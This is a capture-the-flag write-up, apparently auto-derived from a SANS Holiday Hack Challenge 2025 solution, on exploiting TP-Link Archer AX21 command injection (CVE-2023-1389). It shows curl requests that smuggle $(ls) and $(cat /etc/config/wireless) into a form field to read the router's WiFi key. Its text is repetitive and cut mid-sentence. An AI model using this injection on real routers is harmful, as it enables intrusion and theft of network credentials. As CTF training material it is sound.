# TASK 14 - Dosis Network Down

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-930102ADEE52D8E5`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2025
> Original path: ACT 2/ACT2 - TASK14 - Dosis Network Down.md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2025/blob/ae52c4eae2f1b890bdcd4006494744d391f3b5fe/ACT%202/ACT2%20-%20TASK14%20-%20Dosis%20Network%20Down.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** SANS Holiday Hack Challenge 2025
**Difficulty:** 

## Description

Drop by JJ's 24-7 for a network rescue and help restore the holiday cheer. What is the WiFi password found in the router's config?

## Concept

Drop by JJ's 24-7 for a network rescue and help restore the holiday cheer. What is the WiFi password found in the router's config?

## Objective

Drop by JJ's 24-7 for a network rescue and help restore the holiday cheer. What is the WiFi password found in the router's config?

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PROCEDURE :
- PROCEDURE : (command 2)

## Tools

curl, file

## Phases

### analysis: PROCEDURE :

At the 24-7 shop, Janusz tells us that the gnomes have somehow managed to change the wifi router's admin password and 'probably mucked up' all its settings. We are greeted by a login prompt asking us for a password. The screen tells us that the Hardware version is AX21 v2.0. If we follow the suggestion in the hint and search for "archer ax21 v2.0 uci vulnerability", the top result is a statement issued by TP-Link regarding a Remote Code execution Vulnerability CVE-2023-1389. This in turn points

```bash
└─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=$(ls)'
OK

└─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=$(ls)'

bin
cgi-bin
dev
etc
home
lib
lib64
mnt
opt
proc
root
sbin
sys
tmp
usr
var
www
```

**Expected:** └─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=TEST_STRING'
{"data":{"country":"TEST_STRING"},"success":true}

### analysis: PROCEDURE : (command 2)

At the 24-7 shop, Janusz tells us that the gnomes have somehow managed to change the wifi router's admin password and 'probably mucked up' all its settings. We are greeted by a login prompt asking us for a password. The screen tells us that the Hardware version is AX21 v2.0. If we follow the suggestion in the hint and search for "archer ax21 v2.0 uci vulnerability", the top result is a statement issued by TP-Link regarding a Remote Code execution Vulnerability CVE-2023-1389. This in turn points

```bash
┌──(test㉿KaliServer1)-[~]
└─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=$(cat /etc/config/wireless)'

...
...
...

config wifi-iface 'default_radio0'
        option device 'radio0'
        option network 'lan'
        option mode 'ap'
        option ssid 'DOSIS-247_2.4G'
        option encryption 'psk2'
        option key 'SprinklesAndPackets2025!'

config wifi-iface 'default_radio1'
        option device 'radio1'
        option network 'lan'
        option mode 'ap'
        option ssid 'DOSIS-247_5G'
        option encryption 'psk2'
        option key 'SprinklesAndPackets2025!'
```

**Expected:** └─$ curl -k -X POST "https://dosis-network-down.holidayhackchallenge.com/cgi-bin/luci/;stok=/locale?form=country" -d 'operation=write&country=TEST_STRING'
{"data":{"country":"TEST_STRING"},"success":true}

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2025`
- Path: `ACT 2/ACT2 - TASK14 - Dosis Network Down.md`
- Commit: `ae52c4eae2f1b890bdcd4006494744d391f3b5fe`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2025/blob/ae52c4eae2f1b890bdcd4006494744d391f3b5fe/ACT%202/ACT2%20-%20TASK14%20-%20Dosis%20Network%20Down.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
